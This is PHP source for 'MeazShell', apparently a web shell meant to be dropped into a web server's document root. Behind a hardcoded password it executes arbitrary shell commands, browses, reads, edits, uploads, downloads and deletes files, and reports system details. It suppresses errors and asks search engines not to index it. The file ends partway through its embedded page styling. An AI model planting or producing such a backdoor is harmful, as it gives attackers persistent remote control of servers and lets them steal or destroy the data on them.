<?php
/* MeazShell */
$MEAZ = [
    'password'    => 'icarus',
    'session_ttl' => 28800,
    'max_output'  => 2 * 1024 * 1024,
    'max_edit'    => 2 * 1024 * 1024,
    'timeout'     => 120,
    'allowed_ips' => [],
    'shell'       => '',
];

error_reporting(0);
ini_set('display_errors', '0');
ini_set('session.cookie_httponly', '1');
ini_set('session.use_strict_mode', '1');
if (PHP_VERSION_ID >= 70300) {
    session_set_cookie_params(['samesite' => 'Strict', 'httponly' => true]);
}
session_start();

function M($k, $d = null) { global $MEAZ; return $MEAZ[$k] ?? $d; }
function win() { return strtoupper(substr(PHP_OS, 0, 3)) === 'WIN'; }
function out($d, $c = 200) {
    http_response_code($c);
    header('Content-Type: application/json; charset=utf-8');
    header('X-Content-Type-Options: nosniff');
    header('Cache-Control: no-store');
    echo json_encode($d, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}
function ip_ok() {
    $a = M('allowed_ips', []);
    return !$a || in_array($_SERVER['REMOTE_ADDR'] ?? '', $a, true);
}
function pass_ok($p) {
    $s = (string)M('password', '');
    if ($s === '') return false;
    if (preg_match('/^\$2[ayb]\$|\$argon2/i', $s)) return password_verify($p, $s);
    return hash_equals($s, $p);
}
function authed() {
    if (empty($_SESSION['mz_ok'])) return false;
    if (time() - (int)($_SESSION['mz_at'] ?? 0) > (int)M('session_ttl', 28800)) {
        mz_logout();
        return false;
    }
    $_SESSION['mz_at'] = time();
    return true;
}
function mz_logout() {
    foreach (['mz_ok', 'mz_at', 'mz_cwd', 'mz_csrf', 'mz_env'] as $k) unset($_SESSION[$k]);
}
function token() {
    if (empty($_SESSION['mz_csrf'])) $_SESSION['mz_csrf'] = bin2hex(random_bytes(16));
    return $_SESSION['mz_csrf'];
}
function token_ok($t) { return $t && hash_equals(token(), (string)$t); }

function home_dir() {
    return getenv('HOME') ?: getenv('USERPROFILE') ?: default_cwd();
}
function default_cwd() {
    $d = $_SERVER['DOCUMENT_ROOT'] ?? null;
    if ($d && is_dir($d)) return realpath($d) ?: $d;
    $c = getcwd();
    return $c ?: (win() ? 'C:\\' : '/');
}
function cwd() {
    if (!empty($_SESSION['mz_cwd']) && is_dir($_SESSION['mz_cwd'])) return $_SESSION['mz_cwd'];
    return $_SESSION['mz_cwd'] = default_cwd();
}
function cwd_set($p) {
    $r = path_resolve($p);
    if (is_dir($r)) {
        $_SESSION['mz_cwd'] = $r;
        return $r;
    }
    return false;
}
function path_resolve($path, $base = null) {
    $base = $base ?? cwd();
    $path = trim((string)$path);
    if ($path === '') return realpath($base) ?: $base;
    if (isset($path[0]) && $path[0] === '~') $path = home_dir() . substr($path, 1);
    if (win()) {
        if (!preg_match('/^[A-Za-z]:[\\\\\\/]/', $path) && strpos($path, '\\\\') !== 0) {
            $path = $base . DIRECTORY_SEPARATOR . $path;
        }
    } else {
        if ($path[0] !== '/') $path = $base . '/' . $path;
    }
    $path = str_replace(['/', '\\'], DIRECTORY_SEPARATOR, $path);
    $parts = [];
    foreach (explode(DIRECTORY_SEPARATOR, $path) as $i => $p) {
        if ($p === '' || $p === '.') {
            if ($i === 0 && !win()) $parts[] = '';
            continue;
        }
        if ($p === '..') {
            array_pop($parts);
            continue;
        }
        $parts[] = $p;
    }
    if (win()) {
        $norm = implode(DIRECTORY_SEPARATOR, $parts);
    } else {
        $norm = ($parts && $parts[0] === '')
            ? '/' . implode('/', array_slice($parts, 1))
            : implode('/', $parts);
        if ($norm === '') $norm = '/';
    }
    $real = realpath($norm);
    return $real !== false ? $real : $norm;
}
function hsize($n) {
    $n = (float)$n;
    $u = ['B', 'K', 'M', 'G', 'T'];
    $i = 0;
    while ($n >= 1024 && $i < 4) {
        $n /= 1024;
        $i++;
    }
    return ($i === 0 ? (string)(int)$n : number_format($n, 1)) . $u[$i];
}
function perms($p) {
    $t = ($p & 0x4000) ? 'd' : ((($p & 0xA000) === 0xA000) ? 'l' : '-');
    $map = [0x0100=>'r',0x0080=>'w',0x0040=>'x',0x0020=>'r',0x0010=>'w',0x0008=>'x',0x0004=>'r',0x0002=>'w',0x0001=>'x'];
    foreach ($map as $b => $c) $t .= ($p & $b) ? $c : '-';
    return $t;
}
function who() {
    if (function_exists('posix_getpwuid') && function_exists('posix_geteuid')) {
        $u = @posix_getpwuid(@posix_geteuid());
        if (!empty($u['name'])) return $u['name'];
    }
    return (string)(@get_current_user() ?: 'user');
}
function info() {
    return [
        'php'   => PHP_VERSION,
        'os'    => php_uname('s') . ' ' . php_uname('r'),
        'user'  => who(),
        'host'  => gethostname() ?: ($_SERVER['HTTP_HOST'] ?? 'localhost'),
        'cwd'   => cwd(),
        'home'  => home_dir(),
        'shell' => shell_info()['label'],
        'win'   => win(),
    ];
}

function shell_info() {
    static $c = null;
    if ($c !== null) return $c;
    $f = trim((string)M('shell', ''));
    if ($f !== '') return $c = ['type' => 'custom', 'bin' => $f, 'label' => $f];
    if (!win()) {
        foreach (['/bin/bash', '/usr/bin/bash', '/bin/zsh', '/usr/bin/zsh', '/bin/sh', '/usr/bin/sh'] as $b) {
            if (@is_executable($b)) {
                $t = (strpos($b, 'bash') !== false) ? 'bash' : ((strpos($b, 'zsh') !== false) ? 'zsh' : 'sh');
                return $c = ['type' => $t, 'bin' => $b, 'label' => $b];
            }
        }
        return $c = ['type' => 'sh', 'bin' => '/bin/sh', 'label' => '/bin/sh'];
    }
    foreach ([
        'C:\\Program Files\\Git\\bin\\bash.exe',
        'C:\\Program Files (x86)\\Git\\bin\\bash.exe',
        (getenv('ProgramFiles') ?: '') . '\\Git\\bin\\bash.exe',
        (getenv('LOCALAPPDATA') ?: '') . '\\Programs\\Git\\bin\\bash.exe',
    ] as $b) {
        if ($b && @is_file($b)) return $c = ['type' => 'gitbash', 'bin' => $b, 'label' => 'bash'];
    }
    $wsl = (getenv('SystemRoot') ?: 'C:\\Windows') . '\\System32\\wsl.exe';
    if (@is_file($wsl)) return $c = ['type' => 'wsl', 'bin' => $wsl, 'label' => 'wsl'];
    $ps = (getenv('SystemRoot') ?: 'C:\\Windows') . '\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
    if (@is_file($ps)) return $c = ['type' => 'powershell', 'bin' => $ps, 'label' => 'powershell'];
    return $c = ['type' => 'cmd', 'bin' => getenv('ComSpec') ?: 'cmd.exe', 'label' => 'cmd'];
}

function shell_env() {
    $env = [];
    foreach (['PATH','HOME','USER','LOGNAME','LANG','LC_ALL','SHELL','USERPROFILE','SYSTEMROOT','ComSpec','TMP','TEMP','TMPDIR','USERNAME'] as $k) {
        $v = getenv($k);
        if ($v !== false && $v !== '') $env[$k] = $v;
    }
    if (empty($env['PATH'])) {
        $env['PATH'] = win()
            ? 'C:\\Windows\\System32;C:\\Windows;C:\\Windows\\System32\\Wbem'
            : '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin';
    } elseif (!win()) {
        $env['PATH'] .= ':/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin';
    }
    $env['TERM'] = 'xterm-256color';
    $env['COLUMNS'] = '160';
    $env['LINES'] = '48';
    $env['DEBIAN_FRONTEND'] = 'noninteractive';
    if (!empty($_SESSION['mz_env']) && is_array($_SESSION['mz_env'])) {
        foreach ($_SESSION['mz_env'] as $k => $v) {
            if (is_string($k) && (is_string($v) || is_numeric($v))) $env[$k] = (string)$v;
        }
    }
    return $env;
}

function wsl_path($p) {
    if (preg_match('/^([A-Za-z]):[\\\\\\/](.*)$/', $p, $m)) {
        return '/mnt/' . strtolower($m[1]) . '/' . str_replace('\\', '/', $m[2]);
    }
    return str_replace('\\', '/', $p);
}

function shell_script($command, $dir) {
    $cd = 'cd ' . escapeshellarg($dir) . ' 2>/dev/null || cd ' . escapeshellarg($dir);
    return 'export TERM=xterm-256color COLUMNS=160 LINES=48; '
        . 'export PATH="${PATH:-/usr/bin}:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"; '
        . $cd . '; ' . $command;
}

function shell_argv($command, $dir) {
    $sh = shell_info();
    $t = $sh['type'];
    $b = $sh['bin'];
    if ($t === 'bash' || $t === 'zsh' || $t === 'gitbash' || $t === 'custom') {
        return [$b, '-lc', shell_script($command, $dir)];
    }
    if ($t === 'sh') return [$b, '-c', shell_script($command, $dir)];
    if ($t === 'wsl') return [$b, '-e', 'bash', '-lc', shell_script($command, wsl_path($dir))];
    if ($t === 'powershell') {
        $ps = "Set-Location -LiteralPath '" . str_replace("'", "''", $dir) . "'; " . $command;
        return [$b, '-NoProfile', '-NonInteractive', '-Command', $ps];
    }
    return [$b, '/S', '/C', 'cd /d "' . $dir . '" && ' . $command];
}

function shell_run($command, $dir = null) {
    $dir = $dir ?? cwd();
    $timeout = (int)M('timeout', 120);
    $max = (int)M('max_output', 2097152);
    $command = str_replace("\0", '', $command);
    if (trim($command) === '') return [true, '', 0];

    $env = shell_env();
    $argv = shell_argv($command, $dir);

    if (!function_exists('proc_open')) return shell_fb($command, $dir, $max);

    $desc = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
    $opts = ['bypass_shell' => true];
    $proc = @proc_open($argv, $desc, $pipes, $dir, $env, $opts);
    if (!is_resource($proc)) {
        $s = escapeshellarg($argv[0]);
        for ($i = 1; $i < count($argv); $i++) $s .= ' ' . escapeshellarg($argv[$i]);
        $proc = @proc_open($s, $desc, $pipes, $dir, $env);
    }
    if (!is_resource($proc)) return shell_fb($command, $dir, $max);

    fclose($pipes[0]);
    stream_set_blocking($pipes[1], false);
    stream_set_blocking($pipes[2], false);
    $out = $err = '';
    $t0 = microtime(true);
    while (true) {
        $st = proc_get_status($proc);
        $a = stream_get_contents($pipes[1]);
        $b = stream_get_contents($pipes[2]);
        if ($a) $out .= $a;
        if ($b) $err .= $b;
        if (!$st['running']) break;
        if ($timeout > 0 && (microtime(true) - $t0) >= $timeout) {
            $pid = (int)($st['pid'] ?? 0);
            if (win() && $pid) {
                @proc_open('taskkill /F /T /PID ' . $pid, [1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $x);
            } else {
                if ($pid && function_exists('posix_kill')) {
                    @posix_kill(-$pid, 9);
                    @posix_kill($pid, 9);
                }
                @proc_terminate($proc, 9);
            }
            $err .= "\n[timeout {$timeout}s]\n";
            break;
        }
        if (strlen($out) + strlen($err) > $max) {
            @proc_terminate($proc, 9);
            $err .= "\n[truncated]\n";
            break;
        }
        usleep(8000);
    }
    $out .= stream_get_contents($pipes[1]);
    $err .= stream_get_contents($pipes[2]);
    fclose($pipes[1]);
    fclose($pipes[2]);
    $code = proc_close($proc);
    $all = $out;
    if ($err !== '') $all .= (($all !== '' && substr($all, -1) !== "\n") ? "\n" : '') . $err;
    $all = str_replace("\r\n", "\n", $all);
    if (strlen($all) > $max) $all = substr($all, 0, $max) . "\n[truncated]\n";
    return [$code === 0, $all, (int)$code];
}

function shell_fb($command, $dir, $max) {
    if (!function_exists('shell_exec') && !function_exists('exec')) {
        return [false, "shell unavailable\n", 127];
    }
    $sh = shell_info();
    $prev = @getcwd();
    @chdir($dir);
    if ($sh['type'] === 'cmd') {
        $full = 'cd /d ' . escapeshellarg($dir) . ' && ' . $command . ' 2>&1';
    } elseif ($sh['type'] === 'powershell') {
        $full = escapeshellarg($sh['bin']) . ' -NoProfile -NonInteractive -Command '
            . escapeshellarg("Set-Location -LiteralPath '$dir'; $command") . ' 2>&1';
    } else {
        $full = escapeshellarg($sh['bin']) . ' -lc ' . escapeshellarg(shell_script($command, $dir)) . ' 2>&1';
    }
    $out = '';
    $code = 0;
    if (function_exists('shell_exec')) {
        $out = (string)@shell_exec($full);
    } else {
        $lines = [];
        @exec($full, $lines, $code);
        $out = implode("\n", $lines) . (count($lines) ? "\n" : '');
    }
    if ($prev) @chdir($prev);
    $out = str_replace("\r\n", "\n", $out);
    if (strlen($out) > $max) $out = substr($out, 0, $max) . "\n[truncated]\n";
    return [$code === 0, $out, (int)$code];
}

function argv_parse($line) {
    $args = [];
    $cur = '';
    $q = null;
    $len = strlen($line);
    for ($i = 0; $i < $len; $i++) {
        $c = $line[$i];
        if ($q) {
            if ($c === $q) {
                $q = null;
                continue;
            }
            if ($c === '\\' && $i + 1 < $len) {
                $cur .= $line[++$i];
                continue;
            }
            $cur .= $c;
            continue;
        }
        if ($c === '"' || $c === "'") {
            $q = $c;
            continue;
        }
        if ($c === ' ' || $c === "\t") {
            if ($cur !== '') {
                $args[] = $cur;
                $cur = '';
            }
            continue;
        }
        $cur .= $c;
    }
    if ($cur !== '') $args[] = $cur;
    return $args;
}

function has_meta($line) {
    return (bool)preg_match('/(?:\|+|&&|\|\||[;<>`]|\$\(|\$\{|>>?|<<?)/', $line);
}

function rrmdir($d) {
    if (!is_dir($d)) return @unlink($d);
    foreach (@scandir($d) ?: [] as $i) {
        if ($i === '.' || $i === '..') continue;
        $p = $d . DIRECTORY_SEPARATOR . $i;
        is_dir($p) ? rrmdir($p) : @unlink($p);
    }
    return @rmdir($d);
}
function rcopy($s, $d) {
    if (is_dir($s)) {
        if (!is_dir($d)) @mkdir($d, 0755, true);
        foreach (@scandir($s) ?: [] as $i) {
            if ($i === '.' || $i === '..') continue;
            rcopy($s . DIRECTORY_SEPARATOR . $i, $d . DIRECTORY_SEPARATOR . $i);
        }
        return true;
    }
    return @copy($s, $d);
}

function run_ui($line) {
    $line = trim($line);
    if ($line === '') return ['ok' => true, 'output' => '', 'cwd' => cwd()];
    $argv = argv_parse($line);
    $cmd = strtolower($argv[0] ?? '');
    $rest = array_slice($argv, 1);
    $pos = [];
    foreach ($rest as $a) {
        if (!($a !== '' && $a[0] === '-' && $a !== '-' && !preg_match('/^-\d/', $a))) $pos[] = $a;
    }

    if (in_array($cmd, ['clear', 'cls'], true)) {
        return ['ok' => true, 'output' => '', 'cwd' => cwd(), 'clear' => true];
    }
    if (in_array($cmd, ['exit', 'logout'], true)) {
        return ['ok' => true, 'output' => '', 'cwd' => cwd(), 'logout' => true];
    }
    if ($cmd === 'cd' && !has_meta($line)) {
        $t = $pos[0] ?? home_dir();
        $n = cwd_set($t);
        if ($n === false) return ['ok' => false, 'output' => "bash: cd: {$pos[0]}: No such file or directory\n", 'cwd' => cwd(), 'code' => 1];
        return ['ok' => true, 'output' => '', 'cwd' => $n, 'code' => 0];
    }
    if ($cmd === 'pwd' && !has_meta($line)) {
        return ['ok' => true, 'output' => cwd() . "\n", 'cwd' => cwd(), 'code' => 0];
    }
    if (in_array($cmd, ['nano', 'vim', 'vi', 'edit'], true) && !has_meta($line)) {
        $f = $pos[0] ?? null;
        if (!$f) return ['ok' => false, 'output' => "nano: missing file\n", 'cwd' => cwd(), 'code' => 1];
        $p = path_resolve($f);
        if (!file_exists($p)) {
            if (!is_dir(dirname($p))) return ['ok' => false, 'output' => "nano: no such directory\n", 'cwd' => cwd(), 'code' => 1];
            @file_put_contents($p, '');
        }
        if (!is_file($p) || !is_readable($p)) return ['ok' => false, 'output' => "nano: cannot open\n", 'cwd' => cwd(), 'code' => 1];
        if (filesize($p) > M('max_edit')) return ['ok' => false, 'output' => "nano: file too large\n", 'cwd' => cwd(), 'code' => 1];
        return [
            'ok' => true, 'output' => '', 'cwd' => cwd(), 'code' => 0,
            'editor' => [
                'path' => $p,
                'name' => basename($p),
                'content' => file_get_contents($p),
                'writable' => is_writable($p),
            ],
        ];
    }
    if (in_array($cmd, ['download', 'dl'], true) && !has_meta($line)) {
        if (!$pos) return ['ok' => false, 'output' => "download: missing file\n", 'cwd' => cwd(), 'code' => 1];
        $p = path_resolve($pos[0]);
        if (!is_file($p)) return ['ok' => false, 'output' => "download: no such file\n", 'cwd' => cwd(), 'code' => 1];
        return [
            'ok' => true,
            'output' => '',
            'cwd' => cwd(),
            'code' => 0,
            'download' => ['path' => $p, 'name' => basename($p)],
        ];
    }
    if ($cmd === 'export' && !has_meta($line) && $pos) {
        if (!isset($_SESSION['mz_env'])) $_SESSION['mz_env'] = [];
        foreach ($pos as $pair) {
            if (strpos($pair, '=') !== false) {
                [$k, $v] = explode('=', $pair, 2);
                if (preg_match('/^[A-Za-z_][A-Za-z0-9_]*$/', $k)) $_SESSION['mz_env'][$k] = $v;
            }
        }
        return ['ok' => true, 'output' => '', 'cwd' => cwd(), 'code' => 0];
    }
    return null;
}

function run_fb($line) {
    if (has_meta($line)) return null;
    $argv = argv_parse(trim($line));
    if (!$argv) return null;
    $cmd = strtolower($argv[0]);
    $args = array_slice($argv, 1);
    $pos = [];
    $flags = '';
    foreach ($args as $a) {
        if ($a !== '' && $a[0] === '-' && $a !== '-') $flags .= substr($a, 1);
        else $pos[] = $a;
    }
    $dir = cwd();
    switch ($cmd) {
        case 'ls':
        case 'dir':
        case 'll':
            $path = path_resolve($pos[0] ?? '.');
            $long = $cmd === 'll' || strpos($flags, 'l') !== false;
            $all = strpos($flags, 'a') !== false;
            if (!is_dir($path)) {
                if (is_file($path)) return ['ok' => true, 'output' => basename($path) . "\n", 'cwd' => $dir];
                return ['ok' => false, 'output' => "ls: cannot access\n", 'cwd' => $dir, 'code' => 1];
            }
            $o = '';
            foreach (@scandir($path) ?: [] as $n) {
                if ($n === '.' || $n === '..') {
                    if (!$all) continue;
                } elseif (!$all && isset($n[0]) && $n[0] === '.') continue;
                $f = $path . DIRECTORY_SEPARATOR . $n;
                if ($long) {
                    $o .= sprintf("%s %8s %s %s\n", perms(@fileperms($f) ?: 0), hsize(is_dir($f) ? 0 : (@filesize($f) ?: 0)), date('Y-m-d H:i', @filemtime($f) ?: 0), $n . (is_dir($f) ? '/' : ''));
                } else {
                    $o .= $n . (is_dir($f) ? "/\n" : "\n");
                }
            }
            return ['ok' => true, 'output' => $o, 'cwd' => $dir];
        case 'cat':
        case 'type':
            $o = '';
            foreach ($pos as $f) {
                $p = path_resolve($f);
                if (!is_file($p)) {
                    $o .= "cat: $f: No such file or directory\n";
                    continue;
                }
                $o .= file_get_contents($p);
                if (substr($o, -1) !== "\n") $o .= "\n";
            }
            return ['ok' => true, 'output' => $o, 'cwd' => $dir];
        case 'mkdir':
            foreach ($pos as $f) @mkdir(path_resolve($f), 0755, strpos($flags, 'p') !== false);
            return ['ok' => true, 'output' => '', 'cwd' => $dir];
        case 'rm':
            $rec = strpos($flags, 'r') !== false || strpos($flags, 'R') !== false;
            foreach ($pos as $f) {
                $p = path_resolve($f);
                if (is_dir($p) && $rec) rrmdir($p);
                elseif (is_file($p)) @unlink($p);
            }
            return ['ok' => true, 'output' => '', 'cwd' => $dir];
        case 'mv':
            if (count($pos) < 2) return ['ok' => false, 'output' => "mv: missing operand\n", 'cwd' => $dir, 'code' => 1];
            $dest = path_resolve(array_pop($pos));
            foreach ($pos as $f) {
                $src = path_resolve($f);
                $to = is_dir($dest) ? $dest . DIRECTORY_SEPARATOR . basename($src) : $dest;
                @rename($src, $to);
            }
            return ['ok' => true, 'output' => '', 'cwd' => $dir];
        case 'cp':
            if (count($pos) < 2) return ['ok' => false, 'output' => "cp: missing operand\n", 'cwd' => $dir, 'code' => 1];
            $dest = path_resolve(array_pop($pos));
            $rec = strpos($flags, 'r') !== false;
            foreach ($pos as $f) {
                $src = path_resolve($f);
                if (is_dir($src) && !$rec) continue;
                $to = is_dir($dest) ? $dest . DIRECTORY_SEPARATOR . basename($src) : $dest;
                rcopy($src, $to);
            }
            return ['ok' => true, 'output' => '', 'cwd' => $dir];
        case 'touch':
            foreach ($pos as $f) {
                $p = path_resolve($f);
                file_exists($p) ? @touch($p) : @file_put_contents($p, '');
            }
            return ['ok' => true, 'output' => '', 'cwd' => $dir];
        case 'whoami':
            return ['ok' => true, 'output' => who() . "\n", 'cwd' => $dir];
        case 'uname':
            return ['ok' => true, 'output' => php_uname() . "\n", 'cwd' => $dir];
        case 'date':
            return ['ok' => true, 'output' => date('Y-m-d H:i:s T') . "\n", 'cwd' => $dir];
        case 'echo':
            return ['ok' => true, 'output' => implode(' ', $args) . "\n", 'cwd' => $dir];
    }
    return null;
}

function run_line($line) {
    $line = str_replace("\0", '', $line);
    $line = rtrim($line, "\r\n");
    if (trim($line) === '') return ['ok' => true, 'output' => '', 'cwd' => cwd(), 'code' => 0];

    $ui = run_ui($line);
    if ($ui !== null) return $ui;

    list($ok, $out, $code) = shell_run($line, cwd());

    if ($code === 127 || strpos($out, 'shell unavailable') !== false) {
        $fb = run_fb($line);
        if ($fb !== null) return $fb;
    }

    // sync cwd after: cd only via ui; compound cd X && stays in shell only for that process
    return ['ok' => $ok, 'output' => $out, 'code' => $code, 'cwd' => cwd()];
}

function list_dir($path = null) {
    $path = $path ? path_resolve($path) : cwd();
    if (!is_dir($path)) return ['ok' => false, 'error' => 'Not a directory'];
    $items = @scandir($path);
    if ($items === false) return ['ok' => false, 'error' => 'Cannot read'];
    $dirs = $files = [];
    foreach ($items as $name) {
        if ($name === '.') continue;
        $full = $path . DIRECTORY_SEPARATOR . $name;
        if ($name === '..') {
            $dirs[] = ['name' => '..', 'path' => dirname($path), 'type' => 'dir', 'size' => 0, 'hsize' => '-', 'date' => '', 'ext' => ''];
            continue;
        }
        $isDir = is_dir($full);
        $e = [
            'name' => $name,
            'path' => $full,
            'type' => $isDir ? 'dir' : 'file',
            'size' => $isDir ? 0 : (@filesize($full) ?: 0),
            'hsize' => $isDir ? '-' : hsize(@filesize($full) ?: 0),
            'date' => date('Y-m-d H:i', @filemtime($full) ?: 0),
            'ext' => $isDir ? '' : strtolower(pathinfo($name, PATHINFO_EXTENSION)),
            'perm' => @fileperms($full) !== false ? perms(fileperms($full)) : '',
        ];
        if ($isDir) $dirs[] = $e;
        else $files[] = $e;
    }
    usort($dirs, function ($a, $b) {
        if ($a['name'] === '..') return -1;
        if ($b['name'] === '..') return 1;
        return strcasecmp($a['name'], $b['name']);
    });
    usort($files, function ($a, $b) { return strcasecmp($a['name'], $b['name']); });
    return ['ok' => true, 'path' => $path, 'items' => array_merge($dirs, $files)];
}

if (!ip_ok()) {
    http_response_code(403);
    exit('Forbidden');
}

$action = $_GET['action'] ?? $_POST['action'] ?? null;
if ($action !== null) {
    if ($action === 'login' && $_SERVER['REQUEST_METHOD'] === 'POST') {
        $body = json_decode(file_get_contents('php://input'), true) ?: [];
        if (pass_ok((string)($body['password'] ?? ''))) {
            session_regenerate_id(true);
            $_SESSION['mz_ok'] = true;
            $_SESSION['mz_at'] = time();
            $_SESSION['mz_cwd'] = default_cwd();
            out(['ok' => true, 'csrf' => token(), 'cwd' => cwd(), 'info' => info()]);
        }
        usleep(200000);
        out(['ok' => false, 'error' => 'auth'], 401);
    }
    if ($action === 'logout') {
        mz_logout();
        out(['ok' => true]);
    }
    if (!authed()) out(['ok' => false, 'auth' => false], 401);

    $body = [];
    $ct = $_SERVER['CONTENT_TYPE'] ?? '';
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && stripos($ct, 'application/json') !== false) {
        $body = json_decode(file_get_contents('php://input'), true) ?: [];
    }
    $need = ['exec', 'save', 'mkdir', 'delete', 'rename', 'upload', 'touch', 'cd'];
    if (in_array($action, $need, true)) {
        $t = $body['csrf'] ?? $_POST['csrf'] ?? '';
        if (!token_ok($t)) out(['ok' => false, 'error' => 'csrf'], 403);
    }

    if ($action === 'exec') {
        $cmd = (string)($body['cmd'] ?? '');
        if (strlen($cmd) > 65536) out(['ok' => false, 'error' => 'too long'], 400);
        if (!empty($body['cwd']) && is_dir($body['cwd'])) {
            $_SESSION['mz_cwd'] = realpath($body['cwd']) ?: $body['cwd'];
        }
        $r = run_line($cmd);
        if (!empty($r['logout'])) {
            mz_logout();
            $r['auth'] = false;
        }
        $r['csrf'] = token();
        $r['cwd'] = cwd();
        $r['shell'] = shell_info()['label'];
        $r['user'] = who();
        $r['host'] = gethostname() ?: ($_SERVER['HTTP_HOST'] ?? '');
        out($r);
    }
    if ($action === 'ls') {
        $r = list_dir($body['path'] ?? $_GET['path'] ?? cwd());
        $r['csrf'] = token();
        $r['cwd'] = cwd();
        out($r);
    }
    if ($action === 'cd') {
        $n = cwd_set($body['path'] ?? '');
        if ($n === false) out(['ok' => false, 'error' => 'no dir', 'cwd' => cwd()]);
        out(['ok' => true, 'cwd' => $n, 'csrf' => token()]);
    }
    if ($action === 'read') {
        $path = path_resolve($body['path'] ?? $_GET['path'] ?? '');
        if (!is_file($path) || !is_readable($path)) out(['ok' => false, 'error' => 'read'], 400);
        if (filesize($path) > M('max_edit')) out(['ok' => false, 'error' => 'large'], 400);
        out(['ok' => true, 'path' => $path, 'name' => basename($path), 'content' => file_get_contents($path), 'writable' => is_writable($path), 'csrf' => token()]);
    }
    if ($action === 'save') {
        $path = path_resolve($body['path'] ?? '');
        $content = $body['content'] ?? '';
        if ($path === '' || preg_match('#^([A-Za-z]:)?[\\\\\\/]?$#', $path)) out(['ok' => false, 'error' => 'path'], 400);
        if (!is_dir(dirname($path))) out(['ok' => false, 'error' => 'dir'], 400);
        if (file_exists($path) && !is_writable($path)) out(['ok' => false, 'error' => 'perm'], 403);
        if (@file_put_contents($path, $content) === false) out(['ok' => false, 'error' => 'write'], 500);
        out(['ok' => true, 'path' => $path, 'csrf' => token()]);
    }
    if ($action === 'mkdir') {
        $name = $body['name'] ?? '';
        if ($name === '' || strpos($name, '..') !== false) out(['ok' => false, 'error' => 'name'], 400);
        $path = path_resolve(($body['path'] ?? cwd()) . DIRECTORY_SEPARATOR . $name);
        if (!@mkdir($path, 0755, true)) out(['ok' => false, 'error' => 'mkdir'], 500);
        out(['ok' => true, 'csrf' => token()]);
    }
    if ($action === 'touch') {
        $name = $body['name'] ?? '';
        if ($name === '' || strpos($name, '..') !== false) out(['ok' => false, 'error' => 'name'], 400);
        $path = path_resolve(($body['path'] ?? cwd()) . DIRECTORY_SEPARATOR . $name);
        if (@file_put_contents($path, '') === false) out(['ok' => false, 'error' => 'touch'], 500);
        out(['ok' => true, 'path' => $path, 'csrf' => token()]);
    }
    if ($action === 'delete') {
        $path = path_resolve($body['path'] ?? '');
        if (!file_exists($path)) out(['ok' => false, 'error' => 'missing'], 404);
        if ($path === '/' || preg_match('#^[A-Za-z]:[\\\\\\/]?$#', $path)) out(['ok' => false, 'error' => 'root'], 400);
        $ok = is_dir($path) ? rrmdir($path) : @unlink($path);
        if (!$ok) out(['ok' => false, 'error' => 'del'], 500);
        out(['ok' => true, 'csrf' => token()]);
    }
    if ($action === 'rename') {
        $src = path_resolve($body['path'] ?? '');
        $name = $body['name'] ?? '';
        if ($name === '' || preg_match('#[/\\\\]#', $name)) out(['ok' => false, 'error' => 'name'], 400);
        $dst = dirname($src) . DIRECTORY_SEPARATOR . $name;
        if (!@rename($src, $dst)) out(['ok' => false, 'error' => 'rename'], 500);
        out(['ok' => true, 'path' => $dst, 'csrf' => token()]);
    }
    if ($action === 'upload') {
        $dir = path_resolve($_POST['path'] ?? cwd());
        if (!is_dir($dir) || !is_writable($dir)) out(['ok' => false, 'error' => 'dir'], 403);
        if (empty($_FILES['file'])) out(['ok' => false, 'error' => 'file'], 400);
        $f = $_FILES['file'];
        if ($f['error'] !== UPLOAD_ERR_OK) out(['ok' => false, 'error' => 'up'], 400);
        $dest = $dir . DIRECTORY_SEPARATOR . basename($f['name']);
        if (!move_uploaded_file($f['tmp_name'], $dest)) out(['ok' => false, 'error' => 'move'], 500);
        out(['ok' => true, 'path' => $dest, 'csrf' => token()]);
    }
    if ($action === 'download') {
        $path = path_resolve($_GET['path'] ?? '');
        if (!is_file($path) || !is_readable($path)) {
            http_response_code(404);
            exit('nf');
        }
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . rawurlencode(basename($path)) . '"');
        header('Content-Length: ' . filesize($path));
        readfile($path);
        exit;
    }
    if ($action === 'complete') {
        $partial = $body['partial'] ?? '';
        $dir = cwd();
        $prefix = $partial;
        if (preg_match('#[\\\\/]#', $partial)) {
            if (substr($partial, -1) === '/' || substr($partial, -1) === '\\') {
                $dir = path_resolve($partial);
                $prefix = '';
            } else {
                $dir = path_resolve(dirname($partial));
                $prefix = basename($partial);
            }
        }
        $matches = [];
        if (is_dir($dir)) {
            foreach (@scandir($dir) ?: [] as $n) {
                if ($n === '.' || $n === '..') continue;
                if ($prefix === '' || strpos($n, $prefix) === 0) {
                    $full = $dir . DIRECTORY_SEPARATOR . $n;
                    $matches[] = ['name' => $n . (is_dir($full) ? '/' : '')];
                }
            }
        }
        out(['ok' => true, 'matches' => array_slice($matches, 0, 100), 'csrf' => token()]);
    }
    out(['ok' => false, 'error' => 'action'], 400);
}

$ok = authed();
$csrf0 = $ok ? token() : '';
$cwd0 = $ok ? cwd() : '';
$inf0 = $ok ? info() : [];
?><!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>MeazShell</title>
<style>
:root{--bg:#0c0c0c;--p:#161616;--p2:#1e1e1e;--bd:#2d2d2d;--t:#e4e4e4;--m:#8a8a8a;--a:#4ec9b0;--b:#569cd6;--r:#f14c4c;--g:#6a9955;--y:#dcdcaa;--pr:#4ec9b0;--path:#9cdcfe;--font:Consolas,"Cascadia Mono","Courier New",monospace;--ui:system-ui,Segoe UI,sans-serif}
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%;background:var(--bg);color:var(--t);font-family:var(--ui);overflow:hidden}
button,input,textarea{font:inherit;color:inherit}
#login{min-height:100%;display:flex;align-items:center;justify-content:center;background:var(--bg)}
.box{width:320px;padding:28px;background:var(--p);border:1px solid var(--bd)}
.box h1{font-family:var(--font);font-size:18px;font-weight:600;margin-bottom:18px;color:var(--a)}
